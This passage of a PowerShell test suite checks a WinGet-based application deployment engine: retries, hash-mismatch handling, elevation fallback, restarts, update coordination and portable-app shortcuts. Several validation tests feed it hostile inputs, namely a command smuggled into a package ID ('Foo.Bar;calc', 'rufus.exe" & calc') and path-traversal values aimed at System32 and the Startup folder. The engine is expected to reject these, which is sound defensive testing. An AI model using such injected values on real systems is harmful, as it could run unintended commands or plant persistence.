    $c = New-AppTestConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal ($o -join ',') 'Finished:Succeeded' 'outcome'
    $r = Get-Result $c
    Assert-Equal (($r.packages | ForEach-Object { $_.status }) -join ',') 'Succeeded,Succeeded,Succeeded' 'statuses'
    Assert-Equal (($r.packages | ForEach-Object { $_.packageIdentifier }) -join ',') 'Git.Git,7zip.7zip,9MSPC6MP8FM4' 'order kept'
    Assert-Equal ($script:Sim.Packages[0].Args -join ' ') 'install --id Git.Git --exact --source winget --silent --no-upgrade --accept-package-agreements --accept-source-agreements --disable-interactivity' 'command'
    Assert-True (Test-Marker $c) 'marker written'
    Assert-True $script:Sim.TaskRemoved 'task removed'
    Assert-True ($script:Sim.Events -contains 2000 -and $script:Sim.Events -contains 2100) 'events'
    Assert-Equal $r.bootstrap.status 'Healthy' 'healthy WinGet left alone'
    Assert-Equal $script:Sim.RegisterCalls 0 'no repair of a healthy WinGet'
    Save-Result $c 'succeeded'
}

$tests['already installed packages are skipped, never reinstalled'] = {
    Reset-Sim @((New-SimPackage 'Git.Git' 'installed'), (New-SimPackage '7zip.7zip'))
    $c = New-AppTestConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'outcome'
    $r = Get-Result $c
    Assert-Equal (Get-Pkg $r 'Git.Git').status 'AlreadyInstalled' 'status'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 0 'no install call'
    Assert-Equal $r.counts.alreadyInstalled 1 'counted'
}

$tests['a transient failure is retried and then succeeds'] = {
    Reset-Sim @((New-SimPackage 'Git.Git' 'fail-once'))
    $c = New-AppTestConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'outcome'
    Assert-Equal (Get-Pkg (Get-Result $c) 'Git.Git').attempts 2 'two attempts'
}

$tests['a persistent failure is given up after maxAttempts: CompletedWithFailures, never Succeeded'] = {
    Reset-Sim @((New-SimPackage 'Git.Git' 'fail'), (New-SimPackage '7zip.7zip'))
    $c = New-AppTestConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:CompletedWithFailures' 'outcome'
    $p = Get-Pkg (Get-Result $c) 'Git.Git'
    Assert-Equal $p.status 'Failed' 'status'
    Assert-Equal $p.attempts 2 'attempts'
    Assert-Equal $p.exitCode '0x8A150008' 'exit code recorded'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 2 'exactly maxAttempts installs'
    Assert-Equal (Get-Pkg (Get-Result $c) '7zip.7zip').status 'Succeeded' 'others continue'
    Assert-True (Test-Marker $c) 'marker for partial success'
    Assert-True ($script:Sim.Events -contains 2101) 'warning event'
    Save-Result $c 'failures'
}

$tests['hash mismatch with the delayed retry turned off is not retried'] = {
    Reset-Sim @((New-SimPackage 'Git.Git' 'hash'))
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ integrityRetryMinutes = 0 }
    [void] (Invoke-Logons $c)
    $p = Get-Pkg (Get-Result $c) 'Git.Git'
    Assert-Equal $p.status 'Failed' 'status'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 1 'one attempt only'
    Assert-True ($p.message -match 'hash') 'reason'
    Assert-Equal $script:Sim.SourceUpdates.Count 0 'no source refresh'
}

$tests['engine 1.5.0: hash mismatch: one retry 30 min later from a refreshed source; the hash is still checked; a second mismatch is final'] = {
    Reset-Sim @((New-SimPackage 'Google.Chrome' 'hash'), (New-SimPackage 'Git.Git'))
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ maxAttemptsPerPackage = 3 }
    $start = $script:Sim.Now
    [void] (Invoke-Logons $c)
    $r = Get-Result $c
    $p = Get-Pkg $r 'Google.Chrome'
    Assert-Equal "$($p.status) $($p.lifecycle) $($p.failureClass) $($p.exitCode)" 'Failed FailedPermanent HashMismatch 0x8A150011' 'second mismatch is final and permanent (engine 1.6.0: class HashMismatch)'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 2 'exactly one retry'
    Assert-Equal (($script:Sim.SourceUpdates) -join ',') 'winget' 'the source was refreshed once, before the retry'
    Assert-True (($script:Sim.Now - $start).TotalMinutes -ge 30) 'the retry waited the configured delay'
    foreach ($a in @($script:Sim.Packages[0].AllArgs)) { Assert-True (-not (@($a) -match 'ignore-security-hash')) 'the hash check is never skipped' }
    Assert-Equal (Get-Pkg $r 'Git.Git').status 'Succeeded' 'other applications are not held back'
    Assert-True (@($p.history | Where-Object { $_.message -match 'refreshed' }).Count -ge 1) 'the retry is explained in the history'
}

$tests['engine 1.5.0: hash mismatch fixed by the publisher: the retry from the refreshed source installs it'] = {
    Reset-Sim @((New-SimPackage 'Google.Chrome' 'hash-once'))
    $c = New-AppTestConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'installed after the source refresh'
    $p = Get-Pkg (Get-Result $c) 'Google.Chrome'
    Assert-Equal "$($p.status) $($p.detection)" 'Succeeded Installed' 'verified by winget list'
}

$tests['engine 1.5.0: an installer that refuses elevation (Spotify) is run once as the signed-in user without elevation'] = {
    Reset-Sim @((New-SimPackage 'Spotify.Spotify' 'no-elevation'), (New-SimPackage 'Git.Git'))
    $c = New-AppTestConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'outcome'
    $p = Get-Pkg (Get-Result $c) 'Spotify.Spotify'
    Assert-Equal "$($p.status) $($p.detection)" 'Succeeded Installed' 'installed and verified'
    Assert-Equal "$($script:Sim.Packages[0].InstallCalls) $($script:Sim.UserInstalls.Count)" '1 1' 'one elevated attempt, one without elevation'
    Assert-True ($p.message -match 'without administrator rights') 'how it was installed'
}

$tests['engine 1.5.0: refusing elevation and failing without it too: a person is asked, nothing loops'] = {
    Reset-Sim @((New-SimPackage 'Spotify.Spotify' 'no-elevation'))
    $script:Sim.UserInstallResult = @{ ExitCode = $null; TimedOut = $false; Output = ''; Error = 'The task could not be registered (simulated).' }
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ maxAttemptsPerPackage = 3 }
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:CompletedWithFollowUp' 'follow-up, not a failure loop'
    $p = Get-Pkg (Get-Result $c) 'Spotify.Spotify'
    Assert-Equal "$($p.status) $($p.lifecycle)" 'RequiresInteraction ManualActionRequired' 'needs a person'
    Assert-True ($p.message -match 'non-administrator') 'what to do'
    Assert-Equal "$($script:Sim.Packages[0].InstallCalls) $($script:Sim.UserInstalls.Count)" '1 1' 'tried once each way'
}

$tests['engine 1.5.0: without the fallback (userContextFallback off) elevation refusal is a permanent failure'] = {
    Reset-Sim @((New-SimPackage 'Spotify.Spotify' 'no-elevation'))
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ userContextFallback = $false }
    [void] (Invoke-Logons $c)
    $p = Get-Pkg (Get-Result $c) 'Spotify.Spotify'
    Assert-Equal "$($p.status) $($p.failureClass) $($p.exitCode)" 'Failed Elevation 0x8A150056' 'recorded with its code'
    Assert-Equal $script:Sim.UserInstalls.Count 0 'nothing run without elevation'
}

$tests['a package missing from the source is Unavailable without an install attempt'] = {
    Reset-Sim @((New-SimPackage 'Gone.Package' 'notfound'), (New-SimPackage 'Git.Git'))
    $c = New-AppTestConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:CompletedWithFailures' 'outcome'
    Assert-Equal (Get-Pkg (Get-Result $c) 'Gone.Package').status 'Unavailable' 'status'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 0 'not attempted'
}

$tests['packages that need interaction are reported, not attempted: CompletedWithFollowUp'] = {
    Reset-Sim @((New-SimPackage 'Vendor.Interactive' -Interaction required), (New-SimPackage 'Git.Git'))
    $c = New-AppTestConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:CompletedWithFollowUp' 'outcome'
    Assert-Equal (Get-Pkg (Get-Result $c) 'Vendor.Interactive').status 'RequiresInteraction' 'status'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 0 'not attempted'
    Assert-True (Test-Marker $c) 'marker written'
    Assert-True ((Get-Content -LiteralPath (Join-Path $c.dataRoot 'Applications\follow-up.txt') -Raw) -match 'Vendor.Interactive|App Vendor') 'follow-up list'
    Save-Result $c 'followup'
}

$tests['installer failure keeps the installer exit code; the other applications continue (Chrome/Spotify-style failure)'] = {
    Reset-Sim @((New-SimPackage 'Vendor.Broken' 'installer-fail'), (New-SimPackage 'Git.Git'))
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ maxAttemptsPerPackage = 3 }
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:CompletedWithFailures' 'outcome'
    $p = Get-Pkg (Get-Result $c) 'Vendor.Broken'
    Assert-Equal $p.status 'Failed' 'never reported as installed'
    Assert-Equal $p.exitCode '0x8A150006' 'WinGet result kept'
    Assert-True ($p.message -like '*Installer exit code: 1603*') "installer exit code in the message: $($p.message)"
    Assert-Equal $p.installerExitCode '1603' 'installer exit code in result.json'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 3 'three attempts in total, no more'
    Assert-Equal (Get-Pkg (Get-Result $c) 'Git.Git').status 'Succeeded' 'the next application was installed'
    $attempts = @(Get-Content -LiteralPath (Join-Path $c.dataRoot 'Applications\logs\attempts.jsonl') | ForEach-Object { $_ | ConvertFrom-Json } | Where-Object { $_.packageIdentifier -eq 'Vendor.Broken' })
    Assert-Equal (@($attempts | ForEach-Object { $_.installerExitCode }) -join ',') '1603,1603,1603' 'installer exit code in every attempt record'
    $status = Get-Content -LiteralPath (Join-Path $c.dataRoot 'Applications\status.json') -Raw | ConvertFrom-Json
    Assert-True ($status.lastFailure.message -like 'App Vendor.Broken could not be installed*The failure was recorded; deployment is continuing with the remaining applications.') "status message: $($status.lastFailure.message)"
    Assert-Equal $status.failed 1 'failed count'
    Assert-Equal $status.installed 1 'installed count'
    Assert-Equal $status.progress 'unavailable' 'no invented progress'
}

$tests['an installer that may prompt and times out needs a person; not retried for another full timeout (Battle.net-style)'] = {
    Reset-Sim @((New-SimPackage 'Vendor.Prompting' 'timeout' -Interaction mayPrompt), (New-SimPackage 'Git.Git'))
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ maxAttemptsPerPackage = 3 }
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:CompletedWithFollowUp' 'outcome'
    $p = Get-Pkg (Get-Result $c) 'Vendor.Prompting'
    Assert-Equal $p.status 'RequiresInteraction' 'status'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 1 'one attempt only'
    Assert-Equal (Get-Pkg (Get-Result $c) 'Git.Git').status 'Succeeded' 'the other application was installed'
}

$tests['an ordinary timeout is still retried within the attempt budget'] = {
    Reset-Sim @((New-SimPackage 'Vendor.Slow' 'timeout'))
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ maxAttemptsPerPackage = 3 }
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:CompletedWithFailures' 'outcome'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 3 'three attempts'
}

$tests['cancelled installer is RequiresInteraction'] = {
    Reset-Sim @((New-SimPackage 'Vendor.Cancel' 'cancel'))
    $c = New-AppTestConfig $script:Sim.Packages
    [void] (Invoke-Logons $c)
    Assert-Equal (Get-Pkg (Get-Result $c) 'Vendor.Cancel').status 'RequiresInteraction' 'status'
}

$tests['restart required to finish: restart once at the end, verify after sign-in'] = {
    Reset-Sim @((New-SimPackage 'Vendor.NeedsReboot' 'reboot-finish'), (New-SimPackage 'Git.Git'))
    $c = New-AppTestConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal ($o -join ',') 'Rebooting,Finished:Succeeded' 'outcomes'
    $r = Get-Result $c
    Assert-Equal (Get-Pkg $r 'Vendor.NeedsReboot').status 'Succeeded' 'verified after restart'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 1 'not reinstalled'
    Assert-Equal $r.reboots 1 'one restart'
}

$tests['restart required before install: restart immediately, then install'] = {
    Reset-Sim @((New-SimPackage 'Vendor.RebootFirst' 'reboot-now'), (New-SimPackage 'Git.Git'))
    $c = New-AppTestConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal ($o -join ',') 'Rebooting,Finished:Succeeded' 'outcomes'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 2 'installed after the restart'
    Assert-Equal $script:Sim.Packages[1].InstallCalls 1 'later packages installed once, after the restart'
}

$tests['installer-initiated restart resumes without a second restart request'] = {
    Reset-Sim @((New-SimPackage 'Vendor.SelfReboot' 'initiated'))
    $c = New-AppTestConfig $script:Sim.Packages
    $script:Requested = 0
    function Invoke-WdaReboot { param([int] $WarningSeconds, [string] $Reason) $script:Requested++ }
    $o = Invoke-Logons $c
    Assert-Equal ($o -join ',') 'Rebooting,Finished:Succeeded' 'outcomes'
    Assert-Equal $script:Requested 0 'engine did not call shutdown itself'
}

$tests['restart policy never: RequiresRestart is reported, no restart'] = {
    Reset-Sim @((New-SimPackage 'Vendor.NeedsReboot' 'reboot-finish'))
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ restartPolicy = 'never' }
    $o = Invoke-Logons $c
    Assert-Equal ($o -join ',') 'Finished:CompletedWithFollowUp' 'outcome'
    Assert-Equal (Get-Pkg (Get-Result $c) 'Vendor.NeedsReboot').status 'RequiresRestart' 'status'
}

$tests['restart limit is respected'] = {
    Reset-Sim @((New-SimPackage 'Vendor.RebootFirst' 'reboot-now'))
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ maxReboots = 0 }
    $o = Invoke-Logons $c
    Assert-Equal ($o -join ',') 'Finished:CompletedWithFollowUp' 'no restart'
    Assert-True ((Get-Pkg (Get-Result $c) 'Vendor.RebootFirst').message -match 'not allowed') 'reason'
}

$tests['timeout counts as a failed attempt'] = {
    Reset-Sim @((New-SimPackage 'Vendor.Hangs' 'timeout'))
    $c = New-AppTestConfig $script:Sim.Packages
    [void] (Invoke-Logons $c)
    $p = Get-Pkg (Get-Result $c) 'Vendor.Hangs'
    Assert-Equal $p.status 'Failed' 'status'
    Assert-Equal $p.attempts 2 'attempts'
}

$tests['crash during installation: resumes, confirms the package and counts the attempt'] = {
    Reset-Sim @((New-SimPackage 'Vendor.Crash' 'crash'), (New-SimPackage 'Git.Git'))
    $c = New-AppTestConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal ($o -join ',') 'Error,Finished:Succeeded' 'outcomes'
    $p = Get-Pkg (Get-Result $c) 'Vendor.Crash'
    Assert-Equal $p.status 'Succeeded' 'confirmed after the interruption'
    Assert-Equal $p.attempts 1 'attempt counted before the crash'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 1 'not installed twice'
}

$tests['offline until the limit: Offline, packages stay Pending, no marker'] = {
    Reset-Sim @((New-SimPackage 'Git.Git')) -Online $false
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ waitForUpdatesHours = 1; maxRuntimeHours = 1 }
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Offline' 'outcome'
    Assert-True ($o -contains 'WaitingForNetwork') 'waited first'
    Assert-Equal (Get-Pkg (Get-Result $c) 'Git.Git').status 'Pending' 'recoverable pending'
    Assert-True (-not (Test-Marker $c)) 'no marker'
    Assert-True ($script:Sim.Events -contains 2103) 'offline event'
    Save-Result $c 'offline'
}

$tests['network arriving later resumes the run'] = {
    Reset-Sim @((New-SimPackage 'Git.Git')) -Online $false
    $c = New-AppTestConfig $script:Sim.Packages
    Assert-Equal (Invoke-WdaMain $c) 'WaitingForNetwork' 'first start'
    $script:Sim.Online = $true
    Assert-Equal (Invoke-WdaMain $c) 'Finished:Succeeded' 'second start'
}

$tests['WinGet not registered yet: documented registration repairs it, then installs'] = {
    Reset-Sim @((New-SimPackage 'Git.Git'))
    $script:Sim.WinGetHealthy = $false
    $c = New-AppTestConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'outcome'
    $r = Get-Result $c
    Assert-Equal $r.bootstrap.status 'Repaired' 'bootstrap status'
    Assert-Equal $r.bootstrap.method 'registration' 'method'
    Assert-Equal $script:Sim.RegisterCalls 1 'registered once'
}

$tests['WinGet cannot be initialized: Failed clearly, nothing attempted, no marker'] = {
    Reset-Sim @((New-SimPackage 'Git.Git'))
    $script:Sim.WinGetHealthy = $false
    $script:Sim.RegisterFixes = $false
    $c = New-AppTestConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Failed' 'outcome'
    $r = Get-Result $c
    Assert-True ($r.reason -match 'could not be initialized') "reason: $($r.reason)"
    Assert-Equal (Get-Pkg $r 'Git.Git').status 'Pending' 'not attempted, recoverable'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 0 'no install'
    Assert-True (-not (Test-Marker $c)) 'no marker'
    Save-Result $c 'bootstrap-failed'
}

$tests['SYSTEM context is refused before WinGet is touched'] = {
    Reset-Sim @((New-SimPackage 'Git.Git'))
    $script:Sim.IsSystem = $true
    $c = New-AppTestConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Failed' 'outcome'
    Assert-True ((Get-Result $c).reason -match 'SYSTEM') 'reason'
    Assert-Equal $script:Sim.Packages[0].ShowCalls 0 'no WinGet call'
}

$tests['updatesFirst: prepares while Windows Update runs, installs only after it is final'] = {
    Reset-Sim @((New-SimPackage 'Git.Git'))
    $script:Sim.WuTask = $true
    $c = New-AppTestConfig $script:Sim.Packages
    $c.coordination.windowsUpdate.enabled = $true
    $wuDir = Join-Path $c.dataRoot 'Updates'
    New-Item -ItemType Directory -Path $wuDir -Force | Out-Null
    Set-Content -LiteralPath $c.coordination.windowsUpdate.stateFile -Value '{ "final": null, "starts": 1 }'
    Assert-Equal (Invoke-WdaMain $c) 'WaitingForUpdates' 'waits'
    Assert-Equal $script:Sim.Packages[0].ShowCalls 1 'availability checked during preparation'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 0 'nothing installed yet'
    Set-Content -LiteralPath $c.coordination.windowsUpdate.stateFile -Value '{ "final": "CompletedWithFailures" }'
    Assert-Equal (Invoke-WdaMain $c) 'Finished:Succeeded' 'installs after Windows Update'
    Assert-Equal $script:Sim.Packages[0].ShowCalls 1 'preparation not repeated'
}

$tests['updatesFirst: proceeds after waitForUpdatesHours if Windows Update never finishes'] = {
    Reset-Sim @((New-SimPackage 'Git.Git'))
    $script:Sim.WuTask = $true
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ waitForUpdatesHours = 2 }
    $c.coordination.windowsUpdate.enabled = $true
    $o = Invoke-Logons $c
    Assert-True ($o -contains 'WaitingForUpdates') 'waited'
    Assert-Equal $o[-1] 'Finished:Succeeded' 'continued'
}

$tests['updatesFirst: a missing Windows Update engine does not block forever'] = {
    Reset-Sim @((New-SimPackage 'Git.Git'))
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ gatePollMinutes = 40 }
    $c.coordination.windowsUpdate.enabled = $true
    Assert-Equal (Invoke-WdaMain $c) 'Finished:Succeeded' 'continues after 30 minutes without task or state'
}

$tests['install lock held by Windows Update: waits, installs nothing'] = {
    Reset-Sim @((New-SimPackage 'Git.Git'))
    $c = New-AppTestConfig $script:Sim.Packages
    $held = Enter-WdbInstallLock $c.dataRoot 'WindowsUpdate' 0
    try {
        Assert-Equal (Invoke-WdaMain $c) 'WaitingForLock' 'waits'
        Assert-Equal $script:Sim.Packages[0].InstallCalls 0 'nothing installed'
        Assert-True ((Get-WdbInstallLockOwner $c.dataRoot) -match 'WindowsUpdate') 'owner readable'
    } finally { Exit-WdbInstallLock $held }
    Assert-Equal (Invoke-WdaMain $c) 'Finished:Succeeded' 'continues when free'
}

$tests['a restart scheduled by Windows Update stops installation until after it'] = {
    Reset-Sim @((New-SimPackage 'Git.Git'))
    $c = New-AppTestConfig $script:Sim.Packages
    Set-WdbRestartPending $c.dataRoot 'WindowsUpdate' 'test'
    Assert-Equal (Invoke-WdaMain $c) 'WaitingForRestart' 'waits for the restart'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 0 'nothing installed'
    $script:Sim.Boots++
    Assert-Equal (Invoke-WdaMain $c) 'Finished:Succeeded' 'continues after the restart'
}

$tests['the lock is held during every installation'] = {
    Reset-Sim @((New-SimPackage 'Git.Git'))
    $c = New-AppTestConfig $script:Sim.Packages
    $script:LockFreeDuringInstall = $null
    function Install-WdaPackage {
        param([hashtable] $P, [int] $TimeoutMinutes, [string] $LogFile = '')
        $other = Enter-WdbInstallLock $c.dataRoot 'WindowsUpdate' 0
        $script:LockFreeDuringInstall = [bool] $other
        Exit-WdbInstallLock $other
        (Get-SimPackage $P).Installed = $true
        @{ ExitCode = 0; TimedOut = $false; Output = '' }
    }
    Assert-Equal (Invoke-WdaMain $c) 'Finished:Succeeded' 'outcome'
    Assert-True (-not $script:LockFreeDuringInstall) 'Windows Update could not take the lock mid-install'
}

$tests['pending Windows restart before installing: restart once, then install'] = {
    Reset-Sim @((New-SimPackage 'Git.Git'))
    $script:Sim.RebootPending = $true
    $c = New-AppTestConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal ($o -join ',') 'Rebooting,Finished:Succeeded' 'outcomes'
}

$tests['a pending restart that survives the restart does not loop'] = {
    Reset-Sim @((New-SimPackage 'Git.Git'))
    function Test-WdaRebootPending { $true }
    $c = New-AppTestConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal ($o -join ',') 'Rebooting,Finished:Succeeded' 'one restart, then continue'
}

$tests['dependency failed: dependent package is Skipped'] = {
    Reset-Sim @((New-SimPackage 'Microsoft.WSL' 'hash'), (New-SimPackage 'Docker.DockerDesktop' -After @('winget:microsoft.wsl')))
    $c = New-AppTestConfig $script:Sim.Packages
    [void] (Invoke-Logons $c)
    $r = Get-Result $c
    Assert-Equal (Get-Pkg $r 'Docker.DockerDesktop').status 'Skipped' 'skipped'
    Assert-Equal $script:Sim.Packages[1].InstallCalls 0 'not attempted'
}

$tests['unresolved and invalid entries are Unavailable and never reach WinGet'] = {
    $evil = New-SimPackage 'Foo.Bar;calc'
    Reset-Sim @($evil, (New-SimPackage 'Git.Git'))
    $c = New-AppTestConfig $script:Sim.Packages -Unresolved @(@{ key = 'custom:x.y'; packageIdentifier = 'X.Y'; source = 'contoso'; displayName = 'Custom'; reason = 'Source not supported' })
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:CompletedWithFailures' 'outcome'
    $r = Get-Result $c
    Assert-Equal (Get-Pkg $r 'Foo.Bar;calc').status 'Unavailable' 'invalid id'
    Assert-Equal (Get-Pkg $r 'X.Y').status 'Unavailable' 'unresolved'
    Assert-Equal $evil.InstallCalls 0 'never installed'
    Assert-Equal $evil.ShowCalls 0 'never queried'
}

$tests['an app removed from the automated catalog (still named by a saved profile): Skipped with its reason, never installed, not a failure'] = {
    Reset-Sim @((New-SimPackage 'Git.Git'))
    $c = New-AppTestConfig $script:Sim.Packages -Unresolved @(@{ key = 'msstore:9mspc6mp8fm4'; packageIdentifier = '9MSPC6MP8FM4'; source = 'msstore'; displayName = 'Microsoft Whiteboard'; reason = 'Microsoft Whiteboard was removed from the automated catalog on 2026-11-27.'; removed = $true })
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'not a failure'
    $r = Get-Result $c
    $w = Get-Pkg $r '9MSPC6MP8FM4'
    Assert-Equal "$($w.status) $($w.outcome)" 'Skipped Skipped' 'reported as skipped'
    Assert-True ($w.message -match 'removed from the automated catalog') 'with its reason'
    Assert-True (@($r.followUp) -match 'Microsoft Whiteboard') 'listed for the technician'
    Assert-Equal (Get-Pkg $r 'Git.Git').status 'Succeeded' 'the others install'
}


# ------------------------------------------------------------------------------------------------
# Phase 4.2 (engine 1.1.0): portable, Store, manual, deselected, dependencies
# ------------------------------------------------------------------------------------------------

function New-PortableRufus { New-SimPackage 'Rufus.Rufus' -Method 'portable' -Portable @{ executable = 'rufus*.exe'; shortcut = 'Rufus' } }

$tests['portable: machine scope, Start menu shortcut to the versioned file, nothing run'] = {
    $rufus = New-PortableRufus
    $rufus.PortableFiles = @('rufus-4.15.exe')
    Reset-Sim @($rufus)
    $c = New-AppTestConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'outcome'
    Assert-True (($rufus.Args -join ' ') -match '--scope machine') 'installed machine-wide'
    $lnk = Join-Path $script:Sim.ShortcutFolder 'Rufus.lnk'
    Assert-True $script:Sim.Shortcuts.ContainsKey($lnk) 'shortcut created'
    Assert-True ($script:Sim.Shortcuts[$lnk] -like '*\Rufus.Rufus_Microsoft.Winget.Source_8wekyb3d8bbwe\rufus-4.15.exe') 'points at the installed file'
    Assert-Equal $script:Sim.Executed.Count 0 'the tool itself is never executed'
    Assert-True ((Get-Pkg (Get-Result $c) 'Rufus.Rufus').message -match 'Start menu shortcut') 'recorded in the result'
}

$tests['portable: already installed keeps the package and repairs the shortcut; repeating creates no duplicate'] = {
    $rufus = New-PortableRufus
    $rufus.Installed = $true
    Reset-Sim @($rufus)
    New-SimPortableFiles $rufus @('rufus.exe')
    $c = New-AppTestConfig $script:Sim.Packages
    [void] (Invoke-Logons $c)
    Assert-Equal (Get-Pkg (Get-Result $c) 'Rufus.Rufus').status 'AlreadyInstalled' 'status'
    Assert-Equal $rufus.InstallCalls 0 'not reinstalled'
    $c2 = New-AppTestConfig $script:Sim.Packages
    [void] (Invoke-Logons $c2)
    Assert-Equal @(Get-ChildItem -LiteralPath $script:Sim.ShortcutFolder -Filter '*.lnk').Count 1 'one shortcut after two runs'
}

$tests['portable: Ventoy picks the top-level executable (shortest path), never one in a subfolder first'] = {
    $v = New-SimPackage 'Ventoy.Ventoy' -Method 'portable' -Portable @{ executable = 'Ventoy2Disk.exe'; shortcut = 'Ventoy2Disk' }
    $v.PortableFiles = @('ventoy-1.1.17\altexe\Ventoy2Disk.exe', 'ventoy-1.1.17\Ventoy2Disk.exe')
    Reset-Sim @($v)
    $c = New-AppTestConfig $script:Sim.Packages
    [void] (Invoke-Logons $c)
    $target = $script:Sim.Shortcuts[(Join-Path $script:Sim.ShortcutFolder 'Ventoy2Disk.lnk')]
    Assert-True ($target -like '*\ventoy-1.1.17\Ventoy2Disk.exe') "top-level file chosen ($target)"
}

$tests['portable: missing executable is reported as a follow-up, the package stays installed'] = {
    $rufus = New-PortableRufus
    $rufus.PortableFiles = @('readme.txt')
    Reset-Sim @($rufus)
    $c = New-AppTestConfig $script:Sim.Packages
    [void] (Invoke-Logons $c)
    $r = Get-Result $c
    Assert-Equal (Get-Pkg $r 'Rufus.Rufus').status 'Succeeded' 'installed'
    Assert-True ((Get-Pkg $r 'Rufus.Rufus').message -match 'shortcut not created') 'reason recorded'
    Assert-True (($r.followUp -join ' ') -match 'Rufus.Rufus \[shortcut\]') 'listed for follow-up'
    Assert-Equal $script:Sim.Shortcuts.Count 0 'no shortcut'
}

$tests['portable: links and junctions are never followed; a shortcut cannot point outside the package folder'] = {
    $rufus = New-PortableRufus
    $rufus.PortableFiles = @('readme.txt')
    Reset-Sim @($rufus)
    $outside = Join-Path ([IO.Path]::GetTempPath()) ("wda-test-outside-" + [Guid]::NewGuid().ToString('N'))
    New-Item -ItemType Directory -Path $outside -Force | Out-Null
    [IO.File]::WriteAllText((Join-Path $outside 'rufus.exe'), 'MZ')
    $c = New-AppTestConfig $script:Sim.Packages
    New-SimPortableFiles $rufus @('readme.txt')
    $pkgDir = Join-Path $script:Sim.PortableRoot 'Rufus.Rufus_Microsoft.Winget.Source_8wekyb3d8bbwe'
    cmd /c mklink /J "$(Join-Path $pkgDir 'link')" "$outside" | Out-Null
    Assert-True (Test-Path -LiteralPath (Join-Path $pkgDir 'link\rufus.exe')) 'junction exists for the test'
    [void] (Invoke-Logons $c)
    Assert-Equal $script:Sim.Shortcuts.Count 0 'file behind the junction ignored'
    Assert-Equal (Find-WdaPortableExe @($script:Sim.PortableRoot) 'Rufus.Rufus' 'rufus*.exe') $null 'finder returns nothing'
    [IO.Directory]::Delete((Join-Path $pkgDir 'link'))
    Remove-Item -LiteralPath $outside -Recurse -Force
}

$tests['portable: unsafe patterns, names or scopes are rejected before WinGet is called'] = {
    $bad = @(
        @{ executable = '..\..\Windows\System32\cmd.exe'; shortcut = 'X' },
        @{ executable = 'C:\x.exe'; shortcut = 'X' },
        @{ executable = 'rufus.exe'; shortcut = '..\..\Startup\evil' },
        @{ executable = 'rufus.exe" & calc'; shortcut = 'X' }
    )
    foreach ($p in $bad) {
        $s = New-SimPackage 'Rufus.Rufus' -Method 'portable' -Portable $p
        Reset-Sim @($s)
        $c = New-AppTestConfig $script:Sim.Packages
        [void] (Invoke-Logons $c)
        Assert-Equal (Get-Pkg (Get-Result $c) 'Rufus.Rufus').status 'Unavailable' "rejected: $($p.executable) / $($p.shortcut)"
        Assert-Equal $s.InstallCalls 0 'never installed'
    }
    Assert-Equal (Find-WdaPortableExe @('C:\') 'Rufus.Rufus' '..\cmd.exe') $null 'finder refuses a path pattern'
    $s = New-SimPackage 'Rufus.Rufus' -Method 'portable' -Portable @{ executable = 'rufus.exe'; shortcut = 'Rufus' }
    Reset-Sim @($s)
    $c = New-AppTestConfig $script:Sim.Packages
    $c.packages[0].scope = 'user'
    $q = Get-WdaQueue $c
    Assert-True ((Test-WdaPackageSpec $q[0]) -match 'machine scope') 'user scope refused for portable'
}

$tests['mixed plan: WinGet, Microsoft Store and portable packages each use their own source'] = {
